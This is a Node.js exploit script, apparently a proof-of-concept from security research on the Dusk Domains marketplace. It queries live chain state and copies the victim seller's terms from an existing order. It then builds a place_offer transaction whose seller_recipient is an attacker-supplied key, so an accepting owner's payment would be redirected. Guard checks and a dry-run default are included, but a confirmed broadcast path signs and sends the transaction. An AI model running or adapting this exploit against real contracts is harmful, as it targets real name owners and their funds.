#!/usr/bin/env node
/** EX-397 Dusk Domains guarded off-chain offer builder.
 * Default dry-run: live preflight + builds exact place_offer call; never signs.
 * Broadcast path is refused unless CONFIRM_BROADCAST and DUSK_SIGNER_CMD are set;
 * signing is delegated to the user's local Dusk wallet/signer command (keys stay in env).
 */
import fs from 'node:fs'
import crypto from 'node:crypto'
import { spawnSync } from 'node:child_process'
import { fileURLToPath } from 'node:url'
import { makeDriver, callContract } from './lib/driver_client.mjs'

const HERE = fileURLToPath(new URL('.', import.meta.url))
const DRIVER = HERE + 'lib/marketplace.data-driver.wasm'
const EXPECTED_DRIVER_SHA256 = 'b8408dded3b5f6a01cde070491bc798f9f6cdf709851b3526d83cd05c78c38d0'
const MARKETPLACE = 'd8c003e0788548cb78ae029f0d7cfeb91aebc992a9ab200b31ac8967e35842b8'
const NODE = (process.env.DUSK_NODE_URL || 'https://nodes.dusk.network').replace(/\/$/, '')
const INDEXER = (process.env.DUSK_INDEXER_URL || 'https://dusk.domains/api').replace(/\/$/, '')
const CONFIRM_TOKEN = 'I_UNDERSTAND_ACCEPTANCE_REQUIRES_VICTIM_SIGNATURE'
const args = process.argv.slice(2)
const broadcast = args.includes('--broadcast')
if (broadcast && args.includes('--dry-run')) { console.error('ABORT: choose --dry-run or --broadcast'); process.exit(2) }

function hexToBytes(hex, len, label) {
  const clean = String(hex || '').replace(/^0x/i, '')
  if (!new RegExp(`^[0-9a-fA-F]{${len * 2}}$`).test(clean)) throw new Error(`${label} must be ${len}-byte hex`)
  return Array.from(Buffer.from(clean, 'hex'))
}
function arrEq(a, b) { return JSON.stringify(a) === JSON.stringify(b) }

const driverBytes = fs.readFileSync(DRIVER)
const driverSha = crypto.createHash('sha256').update(driverBytes).digest('hex')
if (driverSha !== EXPECTED_DRIVER_SHA256) { console.error('ABORT: marketplace data-driver sha256 mismatch: ' + driverSha); process.exit(2) }
const driver = makeDriver(DRIVER)

// --- preflight live state ---
const block = await (await fetch(NODE + '/graphql', { method: 'POST', headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ query: '{ block(height:-1){ header { height hash timestamp gasLimit } } }' }) })).json()
const header = block?.data?.block?.header
if (!header || !header.height) { console.error('ABORT: could not read live Dusk block'); process.exit(2) }
const height = BigInt(header.height)
const cfgResp = await callContract(NODE, MARKETPLACE, driver, 'config')
const cfg = cfgResp.decoded
const gasPrice = await (await fetch(NODE + '/on/blocks/gas-price', { method: 'POST', body: new Uint8Array() })).json()
const offersApi = await (await fetch(INDEXER + '/marketplace/offers?limit=50')).json()
const order10 = (await callContract(NODE, MARKETPLACE, driver, 'read_order', { id: 10 })).decoded
let openOfferCount = 0
for (let i = 0; i < Number(cfg.next_order_id); i++) {
  try {
    const o = (await callContract(NODE, MARKETPLACE, driver, 'read_order', { id: i })).decoded
    if (o && o.status === 'Open' && o.terms?.kind === 'Offer') openOfferCount++
  } catch {}
}
const preflight = { slotBlockHeight: header.height, blockHash: header.hash, timestamp: header.timestamp,
  marketplace: MARKETPLACE, driverSha256: driverSha, fee_bps: cfg.fee_bps, held_lux: cfg.held_lux,
  new_orders_disabled: cfg.new_orders_disabled, next_order_id: Number(cfg.next_order_id),
  unsettled_orders: cfg.unsettled_orders, open_offer_count: openOfferCount,
  indexer_offers_count: Array.isArray(offersApi.offers) ? offersApi.offers.length : null,
  gas_price_lux_per_gas: gasPrice.median ?? gasPrice.average ?? gasPrice.min,
  target_name_ref_from_order10: { order10_status: order10?.status, order10_kind: order10?.terms?.kind,
    seller_hex: Buffer.from(order10?.terms?.seller || []).toString('hex'),
    seller_manager_hex: Buffer.from(order10?.terms?.seller_manager || []).toString('hex'),
    name_root_hex: Buffer.from(order10?.terms?.name?.key?.root || []).toString('hex') } }
console.log('PREFLIGHT ' + JSON.stringify(preflight))
if (cfg.new_orders_disabled) { console.error('ABORT: marketplace new_orders_disabled=true'); process.exit(2) }
if (cfg.fee_bps !== 250) { console.error('ABORT: live fee_bps changed: ' + cfg.fee_bps); process.exit(2) }
if (!order10 || order10.terms?.kind !== 'Fixed' || !order10.terms?.name) { console.error('ABORT: expected live target order 10 missing'); process.exit(2) }

// --- attacker-controlled values (public keys only, from env; zero placeholders in dry-run) ---
const recipient = process.env.DUSK_RECIPIENT_HEX ? hexToBytes(process.env.DUSK_RECIPIENT_HEX, 96, 'DUSK_RECIPIENT_HEX') : Array(96).fill(0)
const buyerAuth = process.env.DUSK_BUYER_AUTH_HEX ? hexToBytes(process.env.DUSK_BUYER_AUTH_HEX, 32, 'DUSK_BUYER_AUTH_HEX') : Array(32).fill(0)
if (broadcast) {
  if (recipient.every(x => x === 0) || buyerAuth.every(x => x === 0)) { console.error('REFUSED: set DUSK_RECIPIENT_HEX (96-byte) and DUSK_BUYER_AUTH_HEX (32-byte) for broadcast'); process.exit(3) }
  if (buyerAuth.every(x => x === 0) || arrEq(buyerAuth, order10.terms.seller_manager)) { console.error('REFUSED: buyer must be a distinct attacker authority'); process.exit(3) }
}
const amountLux = BigInt(process.env.DUSK_OFFER_AMOUNT_LUX || '5000000000')
if (amountLux < 5000000000n) { console.error('ABORT: marketplace minimum offer is 5 DUSK (5000000000 lux)'); process.exit(2) }
const validUntil = Number(height) + Number(process.env.DUSK_VALID_UNTIL_DELTA || '100000')
const terms = {
  version: 1,
  directory: order10.terms.directory,
  store: order10.terms.store,
  name: order10.terms.name,
  id: Number(cfg.next_order_id),
  kind: 'Offer',
  amount_lux: amountLux.toString(),
  fee_bps: cfg.fee_bps,
  seller: order10.terms.seller,
  seller_manager: order10.terms.seller_manager,
  seller_recipient: recipient,
  buyer: buyerAuth,
  buyer_manager: buyerAuth,
  deadline: validUntil,
  duration_blocks: 0,
  referral: null,
}
let encoded
try { encoded = driver.encodeInput('place_offer', { terms, valid_until: validUntil }) }
catch (e) { console.error('ABORT: driver could not encode place_offer: ' + e.message); process.exit(2) }
const gasLimit = 130_000_000n
const gasPriceLux = BigInt(gasPrice.median ?? gasPrice.min ?? 1)
const prepared = {
  kind: 'contract_call', privacy: 'public', amount: '0',
  contractId: MARKETPLACE,
  fnName: 'place_offer',
  fnArgs: '0x' + Buffer.from(encoded).toString('hex'),
  deposit: amountLux.toString(),
  gas: { limit: gasLimit.toString(), price: gasPriceLux.toString() },
  maxGasCostLux: (gasLimit * gasPriceLux).toString(),
  termsPreview: { ...terms, seller_recipient: `<${recipient.length}-byte key, sha256 ${crypto.createHash('sha256').update(Buffer.from(recipient)).digest('hex').slice(0,16)}>`, buyer: `<${buyerAuth.length}-byte auth, sha256 ${crypto.createHash('sha256').update(Buffer.from(buyerAuth)).digest('hex').slice(0,16)}>` },
  valid_until: validUntil.toString(), encodedBytes: encoded.length,
}
console.log('TERMS ' + JSON.stringify(prepared.termsPreview))
console.log('NO-BROADCAST REASON: place_offer alone only escrows buyer DUSK (refundable). Victim owner must later sign store.transfer_and_call to accept; official web frontend blocks mismatched seller_recipient; expected net now $0. This package documents the conditional path and cannot manufacture victim acceptance.')
console.log('PREPARED_CALL ' + JSON.stringify(prepared))

if (!broadcast) {
  console.log('DRY-RUN: no key read, no transaction signed or sent.')
  process.exit(0)
}
if (process.env.CONFIRM_BROADCAST !== CONFIRM_TOKEN) {
  console.error(`REFUSED: set CONFIRM_BROADCAST=${CONFIRM_TOKEN} to broadcast; no transaction sent`)
  process.exit(3)
}
const signer = process.env.DUSK_SIGNER_CMD
if (!signer) { console.error('REFUSED: set DUSK_SIGNER_CMD to a local Dusk wallet/signer command that reads its own key from env; no key is embedded here'); process.exit(3) }
const payload = JSON.stringify(prepared)
const r = spawnSync(signer, { shell: true, input: payload, encoding: 'utf8', timeout: 120000 })
if (r.stdout) process.stdout.write(r.stdout)
if (r.stderr) process.stderr.write(r.stderr)
if (r.status !== 0) { console.error('ABORT: signer command failed or refused; no transaction acknowledged'); process.exit(4) }
console.log('SIGNER_COMMAND_COMPLETED exit=0 (verify tx on explorer before treating as landed)')
